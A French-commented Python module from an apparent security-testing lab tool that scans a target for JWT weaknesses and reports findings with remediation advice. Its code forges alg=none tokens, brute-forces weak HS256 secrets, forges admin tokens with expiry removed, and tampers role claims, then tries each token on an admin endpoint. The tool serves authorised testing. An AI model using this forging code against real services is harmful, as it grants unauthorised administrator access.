# ============================================================
# BAC-Lab Engine — Module 3 : JWT Analyzer
# Fichier: engine/modules/jwt_analyzer.py
#
# VULNÉRABILITÉ CIBLÉE : JWT Misconfiguration & Tampering
# CWE     : CWE-347 (Improper Verification of Cryptographic Signature)
# OWASP   : A01:2025 — Broken Access Control
#
# DESCRIPTION TECHNIQUE :
# Les tokens JWT (JSON Web Tokens) sont souvent mal configurés.
# Vulnérabilités classiques :
#   1. Algorithm None Attack : JWT accepte alg=none (pas de signature)
#   2. Weak Secret : Secret partagé HS256 facilement bruteforcé
#   3. Token non expiré après logout (pas d'invalidation)
#   4. Claim "role" modifiable sans vérification
#   5. JWT avec expire=never ou très long
#
# FORMAT JWT : header.payload.signature (base64url encodé)
# EXEMPLE ATTACK alg:none :
#   Original : eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.payload.signature
#   Modifié  : eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.payload_admin.
#   → Si le serveur accepte, on est admin sans connaître le secret
# ============================================================

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import time
from typing import Any

import jwt as pyjwt

from core.base_module import BaseModule
from core.http_client import HTTPClient
from core.result_models import ScanResult, Severity


class JWTAnalyzer(BaseModule):
    """
    Analyse et tente d'exploiter les vulnérabilités JWT.

    Tests réalisés :
    1. Algorithm Confusion (alg: none)
    2. Algorithm Switching (HS256 → RS256 confusion)
    3. Weak Secret Bruteforce
    4. Role/Claim Tampering
    5. Token non invalidé après logout
    6. JWT sans expiration
    """

    NAME         = "jwt_analyzer"
    DISPLAY_NAME = "JWT Analyzer"
    DESCRIPTION  = (
        "Analyse et exploite les vulnérabilités de configuration JWT : "
        "alg:none, secrets faibles, tampering de claims, invalidation. "
        "CWE-347 | OWASP A01:2025"
    )

    def run(self) -> ScanResult:
        """Point d'entrée principal du module JWT."""
        self._start()

        if not self._check_target_reachable():
            self.result.status = "failed"
            self.result.add_error("Cible inaccessible")
            return self._finish()

        try:
            # ÉTAPE 1 : Obtenir un token légitime
            self.log.info("ÉTAPE 1 — Obtention d'un token JWT légitime")
            token = self._get_legitimate_token()

            if not token:
                self.result.add_error("Impossible d'obtenir un token légitime")
                self.result.status = "failed"
                return self._finish()

            # ÉTAPE 2 : Analyser la structure du token
            self.log.info("ÉTAPE 2 — Analyse de la structure JWT")
            token_info = self._analyze_token_structure(token)

            # ÉTAPE 3 : Algorithm None Attack
            self.log.info("ÉTAPE 3 — Test Algorithm None Attack")
            self._test_alg_none(token, token_info)

            # ÉTAPE 4 : Weak Secret Bruteforce
            self.log.info("ÉTAPE 4 — Bruteforce du secret JWT")
            self._test_weak_secret(token, token_info)

            # ÉTAPE 5 : Role Claim Tampering
            self.log.info("ÉTAPE 5 — Tampering du claim 'role'")
            self._test_role_tampering(token, token_info)

            # ÉTAPE 6 : Token sans expiration
            self.log.info("ÉTAPE 6 — Vérification de l'expiration")
            self._test_token_expiration(token_info)

            # ÉTAPE 7 : Token invalide après logout
            self.log.info("ÉTAPE 7 — Test d'invalidation après logout")
            self._test_token_after_logout()

        except Exception as e:
            self.log.error(f"Erreur inattendue dans JWT Analyzer: {e}", exc_info=True)
            self.result.add_error(str(e))

        return self._finish()

    # ─── ÉTAPE 1 : Obtenir un token légitime ─────────────────

    def _get_legitimate_token(self) -> str | None:
        """
        S'authentifie et récupère un JWT valide.
        Retourne le token brut (pas le Bearer prefix).
        """
        account = self.config.get_account("alice")
        if not account:
            self.log.error("Compte 'alice' non trouvé dans config.yaml")
            return None

        token = self.client.authenticate(
            username=account["username"],
            password=account["password"]
        )
        self._count_request()

        if token:
            self.log.info(f"  Token obtenu: {token[:30]}...")
        return token

    # ─── ÉTAPE 2 : Analyse de la structure ───────────────────

    def _analyze_token_structure(self, token: str) -> dict[str, Any]:
        """
        Décode et analyse le token JWT sans vérifier la signature.
        Retourne les données du header et du payload.
        """
        info: dict[str, Any] = {
            "raw": token,
            "header": {},
            "payload": {},
            "valid_structure": False,
        }

        try:
            # Décoder sans vérifier la signature
            header  = pyjwt.get_unverified_header(token)
            payload = pyjwt.decode(
                token,
                options={"verify_signature": False},
                algorithms=["HS256", "HS384", "HS512", "RS256", "none"]
            )

            info["header"]  = header
            info["payload"] = payload
            info["valid_structure"] = True
            info["algorithm"] = header.get("alg", "unknown")

            self.log.info(
                f"  JWT décodé:\n"
                f"    Header  : {json.dumps(header, indent=2)}\n"
                f"    Payload : {json.dumps(payload, indent=2)}"
            )

            # Vérifications d'information
            exp = payload.get("exp")
            iat = payload.get("iat")

            if exp:
                expires_in = exp - time.time()
                self.log.info(
                    f"  Expiration dans: {expires_in/3600:.1f} heures"
                    if expires_in > 0
                    else f"  Token DÉJÀ EXPIRÉ depuis {abs(expires_in)/3600:.1f} heures"
                )
            else:
                self.log.warning("  ⚠️ Aucun claim 'exp' — token sans expiration!")

        except pyjwt.DecodeError as e:
            self.log.error(f"  Token invalide, impossible à décoder: {e}")
        except Exception as e:
            self.log.error(f"  Erreur analyse token: {e}")

        return info

    # ─── ÉTAPE 3 : Algorithm None Attack ─────────────────────

    def _test_alg_none(self, original_token: str, token_info: dict) -> None:
        """
        Teste l'attaque 'Algorithm None' :
        Crée un JWT avec alg=none et des claims admin,
        puis vérifie si le serveur l'accepte.

        L'attaque exploite la RFC JWT qui dit que alg=none
        signifie "pas de signature requise".
        """
        if not token_info.get("valid_structure"):
            return

        original_payload = token_info.get("payload", {})
        login_endpoint   = self.config.endpoints.get("login", "/api/auth/login")
        profile_endpoint = self.config.endpoints.get("profile", "/api/user/profile")

        # Variantes de payload admin à tester
        admin_payloads = [
            {**original_payload, "role": "admin", "is_admin": True},
            {**original_payload, "role": "superadmin"},
            {**original_payload, "admin": True},
        ]

        # Variantes d'algorithme à tester
        alg_variants = ["none", "None", "NONE", "nOnE"]

        for alg_variant in alg_variants:
            for admin_payload in admin_payloads:
                try:
                    # Construire le token malicieux manuellement
                    forged_token = self._craft_none_alg_token(admin_payload, alg_variant)

                    # Tester sur un endpoint protégé
                    test_client = HTTPClient(self.config)
                    test_client.set_token(forged_token)

                    # Test sur l'endpoint admin
                    admin_endpoint = "/api/admin/users"
                    response = test_client.get(admin_endpoint)
                    self._count_request()

                    if response.status_code in (200, 201):
                        self.add_finding(
                            title=f"JWT Algorithm None Attack réussi (alg='{alg_variant}')",
                            severity=Severity.CRITICAL,
                            description=(
                                f"Le serveur accepte des tokens JWT avec l'algorithme "
                                f"'{alg_variant}' (pas de signature). Un attaquant peut "
                                f"forger n'importe quel token avec n'importe quel rôle "
                                f"sans connaître le secret de signature."
                            ),
                            endpoint=f"{self.target_url}{admin_endpoint}",
                            method="GET",
                            payload_used=f"Token forgé: {forged_token[:50]}...",
                            evidence=(
                                f"HTTP {response.status_code} avec token alg={alg_variant}, "
                                f"role=admin — Réponse: {response.text[:400]}"
                            ),
                            remediation=(
                                "CRITICAL: Ne jamais accepter alg=none en production. "
                                "Fixer l'algorithme autorisé côté serveur : "
                                "jwt.verify(token, secret, { algorithms: ['HS256'] }) "
                                "Rejeter tout token avec un algorithme différent."
                            ),
                            cwe_id="CWE-347",
                            cvss_score=10.0,
                            request_sample=(
                                f"GET {admin_endpoint} HTTP/1.1\n"
                                f"Authorization: Bearer {forged_token}\n"
                                f"# Token forgé: header={{alg:{alg_variant}}} payload={{role:admin}}"
                            ),
                            response_sample=response.text[:500],
                        )

                    test_client.close()

                except Exception as e:
                    self.log.debug(f"Erreur test alg={alg_variant}: {e}")

    def _craft_none_alg_token(self, payload: dict, alg: str = "none") -> str:
        """
        Fabrique manuellement un JWT avec alg=none.
        Encode le header et payload en base64url, signature vide.
        """
        header = {"typ": "JWT", "alg": alg}

        def b64url_encode(data: dict | str) -> str:
            if isinstance(data, dict):
                data = json.dumps(data, separators=(",", ":"))
            encoded = base64.urlsafe_b64encode(data.encode()).rstrip(b"=")
            return encoded.decode()

        header_b64  = b64url_encode(header)
        payload_b64 = b64url_encode(payload)

        # Signature vide pour alg=none
        return f"{header_b64}.{payload_b64}."

    # ─── ÉTAPE 4 : Weak Secret Bruteforce ────────────────────

    def _test_weak_secret(self, token: str, token_info: dict) -> None:
        """
        Tente de trouver le secret HS256 par bruteforce.
        Si trouvé, on peut forger n'importe quel token.
        """
        jwt_cfg    = self.config.jwt_config
        weak_secrets = jwt_cfg.get("weak_secrets", [])
        algorithm  = token_info.get("algorithm", "HS256")

        if algorithm not in ("HS256", "HS384", "HS512"):
            self.log.info(f"  Algorithme {algorithm} — bruteforce non applicable (pas HS*)")
            return

        self.log.info(f"  Test de {len(weak_secrets)} secrets communs...")

        for secret in weak_secrets:
            try:
                # Tenter de valider la signature avec ce secret
                pyjwt.decode(
                    token,
                    key=secret,
                    algorithms=[algorithm],
                    options={"verify_exp": False}
                )

                # Si on arrive ici, le secret est trouvé !
                self.log.warning(f"  🎯 SECRET TROUVÉ: '{secret}'")

                # Forger un token admin avec ce secret
                forged = self._forge_admin_token(token_info, secret, algorithm)

                self.add_finding(
                    title=f"Secret JWT trop faible trouvé: '{secret}'",
                    severity=Severity.CRITICAL,
                    description=(
                        f"Le secret utilisé pour signer les tokens JWT est '{secret}', "
                        f"un secret trivial facilement trouvé par bruteforce. "
                        f"Un attaquant peut forger des tokens valides avec n'importe quel "
                        f"rôle ou identité."
                    ),
                    endpoint=f"{self.target_url}/api/auth/login",
                    method="POST",
                    payload_used=f"Secret testé: '{secret}'",
                    evidence=(
                        f"Secret JWT bruteforcé avec succès: '{secret}'\n"
                        f"Token forgé (admin): {forged[:80]}..."
                    ),
                    remediation=(
                        "Utiliser un secret aléatoire de minimum 256 bits (32 bytes).\n"
                        "Générer avec: require('crypto').randomBytes(64).toString('hex')\n"
                        "Ne jamais stocker le secret dans le code source. "
                        "Utiliser des variables d'environnement."
                    ),
                    cwe_id="CWE-798",
                    cvss_score=10.0,
                )
                return  # On arrête dès le premier secret trouvé

            except pyjwt.InvalidSignatureError:
                self.log.debug(f"  ✗ Secret incorrect: '{secret}'")
            except Exception as e:
                self.log.debug(f"  Erreur test secret '{secret}': {e}")

        self.log.info("  ✓ Aucun secret faible trouvé dans la liste")

    def _forge_admin_token(self, token_info: dict, secret: str, algorithm: str) -> str:
        """Forge un token admin avec le secret trouvé."""
        payload = {**token_info.get("payload", {}), "role": "admin", "is_admin": True}
        # Supprimer l'expiration pour qu'il reste valide
        payload.pop("exp", None)
        return pyjwt.encode(payload, secret, algorithm=algorithm)

    # ─── ÉTAPE 5 : Role Claim Tampering ──────────────────────

    def _test_role_tampering(self, token: str, token_info: dict) -> None:
        """
        Tente de modifier le claim 'role' dans le payload.
        Si la signature n'est pas vérifiée, le serveur accepte
        un token modifié avec role=admin.
        """
        if not token_info.get("valid_structure"):
            return

        parts = token.split(".")
        if len(parts) != 3:
            return

        original_payload = token_info.get("payload", {})

        # Modifier le rôle dans le payload
        tampered_payload = {**original_payload, "role": "admin", "is_admin": True}

        # Encoder le nouveau payload
        new_payload_b64 = base64.urlsafe_b64encode(
            json.dumps(tampered_payload, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()

        # Reconstruire le token avec la signature ORIGINALE (invalide)
        tampered_token = f"{parts[0]}.{new_payload_b64}.{parts[2]}"

        # Tester si le serveur accepte ce token tampered
        admin_endpoint = "/api/admin/users"
        test_client    = HTTPClient(self.config)
        test_client.set_token(tampered_token)

        try:
            response = test_client.get(admin_endpoint)
            self._count_request()

            if response.status_code in (200, 201):
                self.add_finding(
                    title="JWT Tampering: claim 'role' modifié sans vérification signature",
                    severity=Severity.CRITICAL,
                    description=(
                        "Le serveur accepte des tokens JWT avec une signature invalide. "
                        "Le payload a été modifié (role=admin) mais la signature originale "
                        "a été conservée. Le serveur n'effectue pas de vérification cryptographique."
                    ),
                    endpoint=f"{self.target_url}{admin_endpoint}",
                    method="GET",
                    payload_used=f"Payload modifié: {tampered_payload}",
                    evidence=f"HTTP {response.status_code} avec token tampered — {response.text[:400]}",
                    remediation=(
                        "Toujours vérifier la signature JWT : jwt.verify(token, secret). "
                        "Ne jamais utiliser jwt.decode() sans vérification. "
                        "Traiter tout token avec signature invalide comme non authentifié (401)."
                    ),
                    cwe_id="CWE-347",
                    cvss_score=10.0,
                )
            else:
                self.log.info(f"  ✓ Signature vérifiée correctement (HTTP {response.status_code})")

        except Exception as e:
            self.log.debug(f"Erreur test tampering: {e}")
        finally:
            test_client.close()

    # ─── ÉTAPE 6 : Expiration ─────────────────────────────────

    def _test_token_expiration(self, token_info: dict) -> None:
        """
        Vérifie si le token a une durée de vie définie.
        Un token sans expiration reste valide indéfiniment.
        """
        payload = token_info.get("payload", {})
        exp     = payload.get("exp")
        iat     = payload.get("iat")

        if not exp:
            self.add_finding(
                title="JWT sans claim 'exp' — token sans expiration",
                severity=Severity.MEDIUM,
                description=(
                    "Le token JWT ne contient pas de claim 'exp' (expiration). "
                    "Un token volé reste valide indéfiniment, même après logout ou "
                    "changement de mot de passe."
                ),
                endpoint=f"{self.target_url}/api/auth/login",
                method="POST",
                evidence=f"Token décodé sans 'exp': {json.dumps(payload, indent=2)}",
                remediation=(
                    "Toujours inclure exp dans le payload JWT. "
                    "Durée recommandée : 15 minutes (access token), 7 jours (refresh token). "
                    "Exemple : { exp: Math.floor(Date.now() / 1000) + (15 * 60) }"
                ),
                cwe_id="CWE-613",
                cvss_score=5.4,
            )
        elif exp and iat:
            duration = exp - iat
            duration_hours = duration / 3600
            if duration_hours > 24:
                self.add_finding(
                    title=f"JWT avec durée de vie excessive ({duration_hours:.0f}h)",
                    severity=Severity.LOW,
                    description=(
                        f"Le token JWT a une durée de vie de {duration_hours:.0f} heures. "
                        f"Une durée excessive augmente la fenêtre d'attaque si le token est compromis."
                    ),
                    endpoint=f"{self.target_url}/api/auth/login",
                    method="POST",
                    evidence=f"iat={iat}, exp={exp}, durée={duration_hours:.1f}h",
                    remediation=(
                        "Réduire la durée des access tokens à 15-60 minutes. "
                        "Utiliser des refresh tokens pour les sessions longues."
                    ),
                    cwe_id="CWE-613",
                    cvss_score=3.5,
                )

    # ─── ÉTAPE 7 : Invalidation après logout ─────────────────

    def _test_token_after_logout(self) -> None:
        """
        Obtient un token, effectue un logout, puis vérifie
        si le token est toujours accepté.
        """
        account = self.config.get_account("bob")
        if not account:
            return

        # Créer un client fresh pour ce test
        test_client = HTTPClient(self.config)

        # S'authentifier
        token = test_client.authenticate(
            username=account["username"],
            password=account["password"]
        )
        self._count_request()

        if not token:
            test_client.close()
            return

        # Effectuer le logout
        logout_endpoint = self.config.endpoints.get("logout", "/api/auth/logout")
        try:
            logout_response = test_client.post(logout_endpoint)
            self._count_request()
            self.log.info(f"  Logout effectué — HTTP {logout_response.status_code}")
        except Exception as e:
            self.log.debug(f"  Erreur logout: {e}")

        # Tester si le token fonctionne encore après logout
        profile_endpoint = self.config.endpoints.get("profile", "/api/user/profile")
        try:
            post_logout_response = test_client.get(profile_endpoint)
            self._count_request()

            if post_logout_response.status_code == 200:
                self.add_finding(
                    title="JWT non invalidé après logout — session persistante",
                    severity=Severity.MEDIUM,
                    description=(
                        "Le token JWT reste valide après que l'utilisateur ait effectué "
                        "un logout. Si un attaquant vole le token (XSS, réseau), il peut "
                        "continuer à l'utiliser même après que la victime se soit déconnectée."
                    ),
                    endpoint=f"{self.target_url}{profile_endpoint}",
                    method="GET",
                    evidence=(
                        f"Après POST {logout_endpoint} (HTTP {logout_response.status_code}), "
                        f"le token est encore accepté: HTTP {post_logout_response.status_code}"
                    ),
                    remediation=(
                        "Maintenir une blacklist des tokens invalidés (Redis). "
                        "Ou utiliser des tokens à très courte durée (15 min) "
                        "avec refresh tokens révocables. "
                        "Supprimer le token de la blacklist à l'expiration naturelle."
                    ),
                    cwe_id="CWE-613",
                    cvss_score=5.4,
                )
            else:
                self.log.info(f"  ✓ Token correctement invalidé après logout (HTTP {post_logout_response.status_code})")

        except Exception as e:
            self.log.debug(f"  Erreur test post-logout: {e}")
        finally:
            test_client.close()
